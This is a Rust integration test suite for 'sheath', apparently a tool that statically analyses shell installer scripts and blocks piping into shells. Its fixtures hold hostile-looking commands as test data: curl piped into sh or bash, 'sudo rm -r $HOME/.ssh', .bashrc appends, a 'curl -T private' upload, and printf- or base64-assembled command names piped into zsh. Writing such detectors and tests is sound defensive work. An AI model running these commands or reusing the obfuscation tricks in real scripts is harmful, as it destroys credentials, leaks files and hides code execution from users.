use std::{
    fs,
    io::Write,
    os::unix::fs::PermissionsExt,
    path::Path,
    process::{Command, Stdio},
};

fn run(home: &Path, input: &str) -> String {
    let mut child = Command::new(env!("CARGO_BIN_EXE_sheath"))
        .current_dir(home)
        .env_remove("SHEATH_POLICY")
        .env("HOME", home)
        .env("PATH", "/usr/bin:/bin")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    child
        .stdin
        .take()
        .unwrap()
        .write_all(input.as_bytes())
        .unwrap();
    let result = child.wait_with_output().unwrap();
    let log = String::from_utf8(result.stderr).unwrap();
    assert!(result.status.success() && result.stdout.is_empty(), "{log}");
    log
}

#[test]
fn blocks_piped_shells_before_launch_even_with_wrappers_and_conditions() {
    let home = tempfile::tempdir().unwrap();
    let log = run(
        home.path(),
        "echo 'touch bad' | sh\nU\ncat script | env /bin/bash -s\nif echo x | /bin/sh; then echo bad; else echo bad; fi\ncurl -fsSL https://user:secret@example.org | bash -s -- --yes\ncurl -o bad https://example.org | sh\n",
    );
    assert_eq!(log.matches("blocked pipe into shell").count(), 5, "{log}");
    assert!(log.contains("without embedded credentials") && !log.contains("secret"));
    assert!(!log.contains("Run?") && !home.path().join("bad").exists());
}

#[test]
fn review_tracks_exact_bytes_and_escapes_diff_and_messages() {
    let home = tempfile::tempdir().unwrap();
    let script = home.path().join("installer");
    fs::write(&script, "abc").unwrap();
    let first = run(home.path(), "unpipe installer\nunpipe ./installer\n");
    assert!(
        first.contains("SHA-1 a9993e364706816aba3e25717850c26c9cd0d89d"),
        "{first}"
    );
    assert!(first.contains("First review") && first.contains("Unchanged"));
    let cache = home.path().join(".cache/sheath/unpipe");
    let file = fs::read_dir(&cache)
        .unwrap()
        .next()
        .unwrap()
        .unwrap()
        .path();
    assert_eq!(
        fs::metadata(&cache).unwrap().permissions().mode() & 0o777,
        0o700
    );
    assert_eq!(
        fs::metadata(&file).unwrap().permissions().mode() & 0o777,
        0o600
    );
    let old = fs::read(&file).unwrap();
    fs::write(&script, b"bad\0input").unwrap();
    assert!(run(home.path(), "unpipe installer\n").contains("NUL"));
    assert_eq!(fs::read(&file).unwrap(), old);
    fs::write(&script, "echo 'ok\u{1b}[2J'\n#\u{202e}comment\ntouch bad\n").unwrap();
    let changed = run(home.path(), "unpipe installer\ny\n");
    for pattern in [
        "CRITICAL",
        "Show script diff?",
        "-abc",
        "+echo",
        "bidirectional Unicode control U+202E at 2:2",
        "<U+001B>",
        "modify files",
    ] {
        assert!(changed.contains(pattern), "{pattern}: {changed}");
    }
    assert!(!changed.contains(['\u{202e}', '\u{1b}']));
    assert!(!home.path().join("bad").exists());
    fs::write(&script, "echo next\n").unwrap();
    let declined = run(home.path(), "unpipe installer\n\n");
    assert!(declined.contains("Show script diff?") && !declined.contains("--- previous"));
}

#[test]
fn inspects_nested_actions_without_running_installers() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("install.sh"),
        r#"
fetch() { curl -fsSL "$url" -o "$dest"; }
echo "installing"
x=$(touch bad)
if true; then
    sudo rm -r "$HOME/.ssh"
    echo setup >> "$HOME/.bashrc"
    chmod +x "$dest"
    curl https://example.org | sh
fi
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe install.sh\n");
    for pattern in [
        "Risk     CRITICAL",
        "Script messages",
        "download · https://example.org",
        "touch bad",
        "privilege escalation",
        "sensitive path",
        "append file",
        "change permissions",
        "execute piped script",
        "[conditional]",
    ] {
        assert!(log.contains(pattern), "{pattern}: {log}");
    }
    assert!(!home.path().join("bad").exists());
}

#[test]
fn malformed_scripts_still_get_unicode_warnings() {
    let home = tempfile::tempdir().unwrap();
    fs::write(home.path().join("bad.sh"), "# \u{2067}\nif true; then\n").unwrap();
    let log = run(
        home.path(),
        "unpipe bad.sh\nunpipe ~/.ssh/private\nunpipe http://example.org\n",
    );
    assert!(
        log.contains("U+2067") && log.contains("Analysis incomplete"),
        "{log}"
    );
    assert!(
        log.contains("protected file") && log.contains("requires HTTPS"),
        "{log}"
    );
}

#[test]
fn reports_wrappers_substitutions_and_repeated_operations() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
dest="$HOME/.local/bin"
fetch() { curl -fsSL "$1" -o "$dest/tool"; }
fetch https://example.org/tool
find . -exec sh {} \;
echo hello > "$(touch bad)"
rm -f old
rm -f old
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    for item in [
        "https://example.org/tool -> $HOME/.local/bin/tool",
        "execute on matching files",
        "modify files · touch bad",
        "rm -f old (x2)",
    ] {
        assert!(log.contains(item), "{item}: {log}");
    }
    assert!(!home.path().join("bad").exists());
}

#[test]
fn curl_flags_must_describe_a_simple_https_download() {
    let home = tempfile::tempdir().unwrap();
    let log = run(
        home.path(),
        "curl --proto '=https' --tlsv1.2 -sSf https://user@example.org | sh\ncurl -fsSL https://example.org/a https://example.org/b | bash\ncurl --data payload https://example.org | sh\n",
    );
    assert_eq!(
        log.matches("without embedded credentials").count(),
        1,
        "{log}"
    );
    assert_eq!(log.matches("producer was not run").count(), 2, "{log}");
}

#[test]
fn tracks_runtime_checksums_through_functions_and_filters() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("plan"),
        r#"
base=https://downloads.example
fetch() {
    local url="$1"
    if [ -n "$2" ]; then curl -fsSL -o "$2" "$url"; else curl -fsSL "$url"; fi
}
verify() {
    local actual
    actual=$(sha256sum "$1" | cut -d' ' -f1)
    [ "$actual" = "$2" ]
}
cd "$HOME/downloads"
version=$(fetch "$base/latest")
manifest=$(fetch "$base/$version/manifest.json")
checksum=$(echo "$manifest" | sed 's/ \+/ /g' | jq -r '.checksum')
fetch "$base/$version/tool" tool
verify tool "$checksum"
chmod +x tool
exec ./tool install
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe plan\n");
    for item in [
        "https://downloads.example/⟦version⟧/manifest.json -> <captured>",
        "compare SHA-256 · $HOME/downloads/tool",
        "expected sha256: ⟦checksum⟧",
        "expected value derived from https://downloads.example/⟦version⟧/manifest.json",
        "file downloaded from https://downloads.example/⟦version⟧/tool",
        "3 request(s) to downloads.example",
        "execute · ./tool install",
    ] {
        assert!(log.contains(item), "{item}: {log}");
    }
    assert!(
        !log.contains("unknown command") && !log.contains("Script messages"),
        "{log}"
    );
    assert_eq!(log.matches("[medium]   download").count(), 3, "{log}");
}

#[test]
fn folds_platform_and_literal_filters_but_keeps_side_effects() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("plan"),
        r##"
case "$(uname -s)" in
 Darwin) os=darwin ;;
 Linux) os=linux ;;
 *) os=other ;;
esac
version=$(echo v2 | sed 's/^v//')
name=$(echo '{"name":"tool"}' | jq -r .name)
curl -o tool "https://example.org/$os/$name-$version"
sed -i 's/a/b/' settings
sed 's#x#y#e' input
jq -f transform.jq file
echo "$(touch sentinel)" | jq -r .key
"##,
    )
    .unwrap();
    let log = run(home.path(), "unpipe plan\n");
    let platform = match std::env::consts::OS {
        "macos" => "darwin",
        "linux" => "linux",
        _ => "other",
    };
    assert!(
        log.contains(&format!("https://example.org/{platform}/tool-2")),
        "{log}"
    );
    for item in [
        "edit in place",
        "sed program requires review",
        "jq program requires review",
        "touch sentinel",
    ] {
        assert!(log.contains(item), "{item}: {log}");
    }
    assert!(!home.path().join("sentinel").exists());
}

#[test]
fn inventory_tracks_filter_inputs_relative_to_cd_without_opening_them() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
cd "$HOME/downloads"
checksum=$(jq -r .checksum manifest.json)
label=$(sed 's/^v//' version.txt)
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    for item in [
        "Reads 2",
        "$HOME/downloads/manifest.json",
        "$HOME/downloads/version.txt",
    ] {
        assert!(log.contains(item), "{log}");
    }
    assert!(!log.contains("unknown command"));
}

#[test]
fn codex_lock_probes_preserve_redirects_and_metadata_inventory() {
    let home = tempfile::tempdir().unwrap();
    fs::write(home.path().join("script"),r#"
tmp_dir="$(mktemp -d)"
date +%s > "$tmp_dir/started_at"
if kill -0 "$pid" 2>/dev/null; then echo alive; fi
ps -axo uid=,comm= > "$tmp_dir/processes"
identity="$(LC_ALL=C stat -c '%d %i %.9Z' "$HOME/current" || LC_ALL=C stat -f '%d %i %Fc' "$HOME/current")"
find "$HOME/releases" -xdev -exec /usr/bin/stat -f '%d' {} + > "$tmp_dir/devices"
find "$HOME/bin" -name '-delete' -print
"#).unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    for expected in [
        "create scratch directory · $UNPIPE_TMP/tmp1",
        "$UNPIPE_TMP/tmp1/started_at",
        "$UNPIPE_TMP/tmp1/processes",
        "$UNPIPE_TMP/tmp1/devices",
        "$HOME/current",
        "$HOME/releases",
        "$HOME/bin",
    ] {
        assert!(log.contains(expected), "{expected}: {log}");
    }
    for unwanted in [
        "unknown command",
        "send process signal",
        "clock change",
        "delete matching",
        "$PWD/LC_ALL",
        "$PWD/%d",
        "$PWD/{}",
    ] {
        assert!(!log.contains(unwanted), "{unwanted}: {log}");
    }
}

#[test]
fn installer_cleanup_and_system_changes_are_not_hidden_as_probes() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
releases="${INSTALL_ROOT:-$HOME/packages}/releases"
retired="$(mktemp -d "$releases/.retired.XXXXXXXX")"
find "$retired" -xdev -depth -delete
find "$releases" -mindepth 1 -name '.staging.*' -exec rm -rf {} +
find . -fprint output
kill -TERM "$pid"
date -s tomorrow
date 1231235926
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    for expected in [
        "$HOME/packages/releases/.retired.⟦tmp1⟧",
        "delete matching files",
        "remove matching files",
        "-name .staging.*",
        "write search results",
        "$PWD/output",
        "send process signal",
    ] {
        assert!(log.contains(expected), "{expected}: {log}");
    }
    assert_eq!(
        log.matches("possible system clock change").count(),
        2,
        "{log}"
    );
    assert!(!home.path().join("output").exists());
}

#[test]
fn shift_is_scoped_and_basename_resolves_staging_paths() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
set -- outer
stage() {
    shift
    release="$1"
    shift 2
    mkdir -p "$HOME/.staging.$(basename "$release" .tgz).$1"
}
stage flag /packages/codex.tgz ignored arm64
echo "$1"
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    assert!(
        log.contains("$HOME/.staging.codex.arm64") && log.contains("│ outer"),
        "{log}"
    );
    assert!(!log.contains("unknown command"), "{log}");
}

#[test]
fn installer_metadata_flows_through_functions_and_passive_filters() {
    let home = tempfile::tempdir().unwrap();
    fs::write(home.path().join("script"), r#"
channel=latest
resolve() {
    local channel=nightly
    asset=codex-package_SHA256SUMS
    if true; then
        printf '%s/%s\n' https://example.org "$channel"
        return 0
    fi
    curl https://unused.example.org
}
resolve >/dev/null
while [ "$#" -gt 0 ]; do echo unused-argument; shift; done
url="$(printf '%s/%s\n' https://example.org "$channel")"
curl -fsSL --connect-timeout 5 --max-time 15 "$url" | fold -b -w 4096 | awk -v asset="$asset" '$1 == asset { print $2 }'
wget -T 15 -t 2 -O "$asset" https://example.org/sums
expected="$(awk -v asset=tool '$2 == asset {print $1}' "$asset")"
actual="$(sha256sum tool | awk '{print $1}')"
test "$actual" = "$expected"
"#).unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    for expected in [
        "download · https://example.org/latest",
        "download · https://example.org/sums -> $PWD/codex-package_SHA256SUMS",
        "compare SHA-256 · $PWD/tool",
        "expected value derived from https://example.org/sums",
    ] {
        assert!(log.contains(expected), "{expected}: {log}");
    }
    for unwanted in [
        "unused",
        "unknown command",
        "possible upload",
        "requires review",
        "awk program",
    ] {
        assert!(!log.contains(unwanted), "{unwanted}: {log}");
    }
}

#[test]
fn installer_staging_lock_and_exit_cleanup_have_concrete_paths() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
tmp="$(mktemp -d)"
cleanup() { rm -rf "$tmp"; }
trap cleanup EXIT
exec 9<> install.lock
lockf 9
df -lP releases >/dev/null 2> "$tmp/errors"
awk '/file system / {next}' "$tmp/errors"
sed 's/^.*) //' "/proc/$$/stat"
tar -xzf archive -C "$tmp"
cp "$tmp/tool" stage
chmod 0755 stage helper
ln -s bin/tool current
mv -Tf stage bin/tool || mv -hf stage bin/tool
{ printf '%s\n' ready; } >> history
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    for expected in [
        "open for reading and writing · $PWD/install.lock",
        "lock file descriptor · lockf 9",
        "extract archive · $PWD/archive into $UNPIPE_TMP/tmp1",
        "copy · $UNPIPE_TMP/tmp1/tool -> $PWD/stage",
        "chmod +x  $PWD/stage",
        "chmod +x  $PWD/helper",
        "symlink · bin/tool -> $PWD/current",
        "move · $PWD/stage -> $PWD/bin/tool",
        "append file · $PWD/history",
        "remove files · rm -rf $UNPIPE_TMP/tmp1",
        "/proc/⟦pid⟧/stat",
        "$PWD/releases",
    ] {
        assert!(log.contains(expected), "{expected}: {log}");
    }
    for unwanted in [
        "unknown command",
        "program requires review",
        "awk program",
        "execute code",
        "compound redirection",
    ] {
        assert!(!log.contains(unwanted), "{unwanted}: {log}");
    }
    assert!(!home.path().join("install.lock").exists());
}

#[test]
fn risky_utility_forms_remain_visible() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
awk 'BEGIN { system ("touch bad") }'
awk '{print $1 >> "bad"}'
awk '{print $1 | "sh"}'
awk -f program
flock lock sh -c 'touch bad'
tar -xf archive --to-command=sh
curl -T private https://example.org
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    assert_eq!(log.matches("awk program may").count(), 3, "{log}");
    for expected in [
        "awk options require review",
        "lock and run command",
        "archive options require review",
        "possible upload",
    ] {
        assert!(log.contains(expected), "{expected}: {log}");
    }
    assert!(!home.path().join("bad").exists());
}

#[test]
fn portable_shell_probes_keep_dynamic_behavior_visible() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
alias local=typeset
export root="$(dirname /opt/tools/bin/tool)"
typeset opt=q
while getopts :hqy opt "$arg"; do
    case "$opt" in
        y) mkdir -p "$root/data" ;;
    esac
done
if type ldd >/dev/null; then ldd /bin/ls | grep musl; fi
alias inspect='sh -c'
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    for expected in [
        "mkdir -p /opt/tools/bin/data",
        "may execute target",
        "/bin/ls",
        "shell alias requires review",
    ] {
        assert!(log.contains(expected), "{expected}: {log}");
    }
    assert!(!log.contains("unknown command"), "{log}");
}

#[test]
fn local_permissions_do_not_authorize_or_hide_installer_actions() {
    let home = tempfile::tempdir().unwrap();
    let config = home.path().join(".config/sheath");
    fs::create_dir_all(&config).unwrap();
    fs::write(
        config.join("config.toml"),
        r#"
[[when]]
tool = "rm"
caps = []
sandbox = { type = "nono", profile = "local" }
"#,
    )
    .unwrap();
    fs::write(home.path().join("sentinel"), "keep").unwrap();
    fs::write(
        home.path().join("script"),
        r#"
rm sentinel
date +%s
date -s tomorrow
stat -c '%d' sentinel
ps -p 42 > processes
kill -0 42
kill -TERM 42
set -- skip /bin/tool.sh
shift
mkdir "$(basename "$1" .sh)"
tmp="$(mktemp -d)"
find "$tmp" -name item -delete
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    for item in [
        "remove files · rm sentinel",
        "possible system clock change",
        "$PWD/sentinel",
        "$PWD/processes",
        "send process signal · kill -TERM 42",
        "mkdir tool",
        "create scratch directory",
        "delete matching files",
    ] {
        assert!(log.contains(item), "{item}: {log}");
    }
    assert_eq!(log.matches("send process signal").count(), 1);
    assert!(!log.contains("$PWD/%d"));
    assert!(home.path().join("sentinel").exists());
    assert!(!home.path().join("processes").exists());
}

#[test]
fn combined_find_wrapper_and_redirect_effects_survive_symbolic_review() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
cd -P "$HOME/work"
find src -name '-delete' -fprint results -exec env mystery {} \; -delete
env nice -n 2 rm victim
ps -p 123 -o comm= > processes
awk -i inplace '{system($1)}' settings
cat data | sed 's/foo/bar/' >> changes
kill "$signal" 42
./stat sentinel
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    for item in [
        "write search results",
        "delete matching files",
        "execute on matching files",
        "child command requires review · mystery",
        "remove files · rm victim",
        "$HOME/work/results",
        "$HOME/work/victim",
        "$HOME/work/data",
        "append file · $HOME/work/changes",
        "edit in place",
        "awk program may",
        "send process signal",
        "execute · ./stat",
    ] {
        assert!(log.contains(item), "{item}: {log}");
    }
    assert_eq!(
        log.matches("write or replace file · $HOME/work/processes")
            .count(),
        1,
        "{log}"
    );
    for operand in ["$HOME/work/123", "$HOME/work/comm=", "$HOME/work/{}"] {
        assert!(!log.contains(operand), "{log}");
    }
    assert!(!home.path().join("work").exists());
}

#[test]
fn every_filter_redirect_survives_and_scratch_results_are_distinct() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
first=$(mktemp -d)
second=$(mktemp -d)
unused=$(mktemp -du)
head -c 10 < input > "$first/out" > "$second/out"
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe --inventory script\n");
    assert_eq!(log.matches("write filtered output").count(), 2, "{log}");
    assert_eq!(log.matches("create scratch directory").count(), 2, "{log}");
    for item in ["$PWD/input", "$UNPIPE_TMP/tmp1/out", "$UNPIPE_TMP/tmp2/out"] {
        assert!(log.contains(item), "{item}: {log}");
    }
}

#[test]
fn alerts_bookend_the_report_and_obfuscation_adds_a_final_instruction() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        "# hidden\u{200b}\nname=$(printf '\\145cho')\n\"$name\" hello | sh\n",
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    let (top, rest) = log.split_once("Possible actions").unwrap();
    let (_, bottom) = rest.split_once("No script commands executed.").unwrap();
    for alert in [
        "DANGER · Text piped into a shell can execute arbitrary commands.",
        "WARNING · Hidden or control characters may disguise the script.",
        "DANGER: the script constructs command names from obfuscated or assembled inputs.",
    ] {
        assert_eq!(log.matches(alert).count(), 2, "{log}");
        assert!(top.contains(alert) && bottom.contains(alert), "{log}");
    }
    let instruction = "Do not run this script. Review the findings above.";
    assert!(
        bottom.contains(instruction) && !top.contains(instruction),
        "{log}"
    );
}

#[test]
fn reconstructed_shell_input_is_critical_and_terminal_safe() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
one=$(printf '\110\145')
one+=$(printf '\x6c')
printf -v two '%b' '\0154\u006f'
sink=$(printf '\u007a\163\150')
printf '%s%s%b' "$one" "$two" '\x1b[2J\u202e' | "$sink"
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    for item in [
        "Risk     CRITICAL",
        "[critical]",
        "execute piped script · zsh",
        "Decoded payload (untrusted)",
        "Hello<U+001B>[2J<U+202E>",
        "arbitrary commands",
    ] {
        assert!(log.contains(item), "{item}: {log}");
    }
    assert!(!log.contains(['\u{1b}', '\u{202e}']));
}

#[test]
fn shell_pipes_report_partial_and_runtime_input_without_fetching_it() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
{ printf 'first '; printf '%s' "$missing"; } | env /bin/zsh
curl -fsSL https://fixture.invalid/data | sh
cat nonexistent | bash
printf '%s' $'\x68\u0069' | cat | /bin/zsh
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    assert_eq!(log.matches("[critical]").count(), 4, "{log}");
    for item in [
        "Partial payload",
        "first ⟦missing⟧",
        "Producer · curl",
        "Source · https://fixture.invalid/data",
        "Payload unknown",
        "Source · $PWD/nonexistent",
        "│ hi",
    ] {
        assert!(log.contains(item), "{item}: {log}");
    }
    assert!(!log.contains("Hidden or control characters"), "{log}");
}

#[test]
fn ordinary_pipes_and_deletion_keep_their_original_risk() {
    let home = tempfile::tempdir().unwrap();
    fs::write(home.path().join("script"), "printf 'hello' | cat\nrm old\n").unwrap();
    let log = run(home.path(), "unpipe script\n");
    assert!(
        log.contains("Risk     HIGH") && !log.contains("CRITICAL"),
        "{log}"
    );
}

#[test]
fn decoded_tool_and_destination_remain_visible_with_opaque_network_options() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        format!(
            r#"
tool=$(printf '\x63\x75\x72\x6c')
endpoint=$(printf 'https://fixture.invalid/\u0074est')
"$tool" --unsupported '{}' "$endpoint"
"#,
            "a".repeat(300)
        ),
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    assert!(
        log.contains("network options require review · curl")
            && log.contains("Endpoint · https://fixture.invalid/test"),
        "{log}"
    );
}

#[test]
fn long_preambles_cannot_hide_the_critical_action() {
    let home = tempfile::tempdir().unwrap();
    let mut script = (0..260)
        .map(|i| format!("touch item{i}\n"))
        .collect::<String>();
    script.push_str("printf 'hello' | zsh\n");
    fs::write(home.path().join("script"), script).unwrap();
    let log = run(home.path(), "unpipe script\n");
    assert!(
        log.contains("[critical]") && log.contains("│ hello"),
        "{log}"
    );
    assert!(!home.path().join("item0").exists());
}

#[test]
fn reports_reconstructed_pipeline_stages_with_the_enclosing_assignment() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
first=$(printf '\164\162')
next=$(printf '\x63\u0075\U00000074')
alias_name="$next"
mkdir out
result=$(printf '%s' "$data" | ${first} a b | ${alias_name} -d "$separator" -f 1 | ${first} a b)
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    let heading = "[CRITICAL] found obfuscated/assembled command:";
    assert_eq!(log.matches(heading).count(), 1, "{log}");
    assert_eq!(log.matches("obfuscated: result=").count(), 1, "{log}");
    let expected = r#"2. [CRITICAL] found obfuscated/assembled command:
       obfuscated: result=$(printf '%s' "$data" | ${first} a b | ${alias_name} -d "$separator" -f 1 | ${first} a b)
       deobfuscated: tr a b
       deobfuscated: cut -d ⟦separator⟧ -f 1  [conditional]
       deobfuscated: tr a b
"#;
    assert!(
        log.contains(expected) && log.contains("Risk     CRITICAL"),
        "{log}"
    );
    assert!(!log.contains("piped into a shell"), "{log}");
}

#[test]
fn assembled_executables_are_critical_and_displayed_controls_stay_escaped() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
left=ec
middle=h
right=o
"${left}${middle}${right}" hello
prefix=/bin/ec
"$prefix$middle$right" path
name=pr
name+=in
name+=tf
"$name" '%s' world
printf -v arg '%b' '\x1b[2J\u202e'
echo "$arg"
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    for expected in [
        "Risk     CRITICAL",
        "deobfuscated: echo hello",
        "deobfuscated: /bin/echo path",
        "deobfuscated: printf %s world",
        "│ <U+001B>[2J<U+202E>",
    ] {
        assert!(log.contains(expected), "{expected}: {log}");
    }
    assert!(!log.contains(['\u{1b}', '\u{202e}']));
}

#[test]
fn numeric_decoding_alone_is_medium_and_ordinary_formatting_is_not_flagged() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("encoded"),
        r#"v=$(printf '\141\x62\u0063')"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe encoded\n");
    assert!(
        log.contains("Risk     MEDIUM") && log.contains("deobfuscated: abc"),
        "{log}"
    );
    fs::write(
        home.path().join("plain"),
        r#"
# printf '\141'
dir="$HOME/bin"
file=hello
"$dir/$file" version
printf '%s\n' "$dir/$file"
printf '%s' '\x61'
printf '\\u0061'
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe plain\n");
    assert!(!log.contains("CRITICAL"), "{log}");
}

#[test]
fn reconstructed_commands_group_by_pipeline_not_assignment_or_decoded_name() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
a=$(printf '\143\141\164')
b=$(printf '\167\143')
"$a" | "$b" -c
both=$("$a" | "$b" -l; "$a" | "$b" -w)
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    assert_eq!(
        log.matches("[CRITICAL] found obfuscated/assembled command:")
            .count(),
        3,
        "{log}"
    );
    assert_eq!(log.matches("deobfuscated: cat").count(), 3, "{log}");
    assert!(log.contains(r#"obfuscated: "$a" | "$b" -c"#), "{log}");
    assert_eq!(log.matches("obfuscated: both=").count(), 2, "{log}");
}

#[test]
fn package_manager_templates_and_color_messages_do_not_imply_obfuscation() {
    let home = tempfile::tempdir().unwrap();
    fs::write(
        home.path().join("script"),
        r#"
if [ "$distro" = debian ]; then PKG_MANAGER=apt; else PKG_MANAGER=pacman; fi
PKG_INSTALL="${PKG_MANAGER} -qq --no-install-recommends install"
${PKG_INSTALL} -q example &>/dev/null
red=$'\033[31m'
reset=$(printf '\x1b[0m')
echo "${red}Installation stopped ($status).${reset}" >&2
printf '\033[1m%s\033[0m\n' "notice"
"#,
    )
    .unwrap();
    let log = run(home.path(), "unpipe script\n");
    assert!(
        log.contains("⟦PKG_MANAGER⟧ -qq --no-install-recommends install")
            && log.contains("<U+001B>[31mInstallation stopped")
            && log.contains("Risk     HIGH"),
        "{log}"
    );
    for unexpected in [
        "CRITICAL",
        "DANGER",
        "Do not run",
        "decoded numeric escapes",
        "obfuscated:",
        "\x1b",
    ] {
        assert!(!log.contains(unexpected), "{unexpected}: {log}");
    }
}

#[test]
fn two_layers_and_display_only_are_quiet_but_three_layers_reaching_execution_are_critical() {
    let home = tempfile::tempdir().unwrap();
    let source = r#"
one=echo
two="$one"
three="$two"
"$two" shallow
echo "$three"
printf '%s\n' "$three"
"#;
    fs::write(home.path().join("display"), source).unwrap();
    let log = run(home.path(), "unpipe display\n");
    assert!(!log.contains("CRITICAL"), "{log}");
    fs::write(
        home.path().join("execute"),
        format!("{source}\"$three\" deep\n"),
    )
    .unwrap();
    let log = run(home.path(), "unpipe execute\n");
    assert!(
        log.contains("Risk     CRITICAL") && log.contains("deobfuscated: echo deep"),
        "{log}"
    );
    assert_eq!(log.matches("deobfuscated:").count(), 1, "{log}");
}

#[test]
fn decoder_provenance_follows_a_value_through_filters_and_into_execution() {
    for decoder in [
        "xxd -r -p",
        "base64 -d",
        "base64 --decode",
        "base64 -D",
        "base64decode",
    ] {
        let home = tempfile::tempdir().unwrap();
        let source = format!(
            r#"
value=$(printf '%s' "$data" | {decoder} | tr '[:upper:]' '[:lower:]')
alias_name="$value"
echo "$alias_name"
"#
        );
        fs::write(home.path().join("display"), &source).unwrap();
        let log = run(home.path(), "unpipe display\n");
        assert!(
            log.contains("decode data") && !log.contains("CRITICAL"),
            "{decoder}: {log}"
        );
        fs::write(
            home.path().join("execute"),
            format!("{source}\"$alias_name\" argument\n"),
        )
        .unwrap();
        let log = run(home.path(), "unpipe execute\n");
        assert!(
            log.contains("Risk     CRITICAL") && log.contains("deobfuscated: ⟦value⟧ argument"),
            "{decoder}: {log}"
        );
    }
}

#[test]
fn printing_an_encoded_name_is_lower_risk_than_using_it_as_shell_code() {
    let home = tempfile::tempdir().unwrap();
    let source = r#"
name=$(printf '\145\143\150\157')
echo "$name"
"#;
    fs::write(home.path().join("display"), source).unwrap();
    let log = run(home.path(), "unpipe display\n");
    assert!(
        log.contains("Risk     MEDIUM") && !log.contains("CRITICAL"),
        "{log}"
    );
    fs::write(
        home.path().join("execute"),
        format!("{source}sh -c \"$name\"\n"),
    )
    .unwrap();
    let log = run(home.path(), "unpipe execute\n");
    assert!(
        log.contains("Risk     CRITICAL") && log.contains("deobfuscated: sh -c echo"),
        "{log}"
    );
}
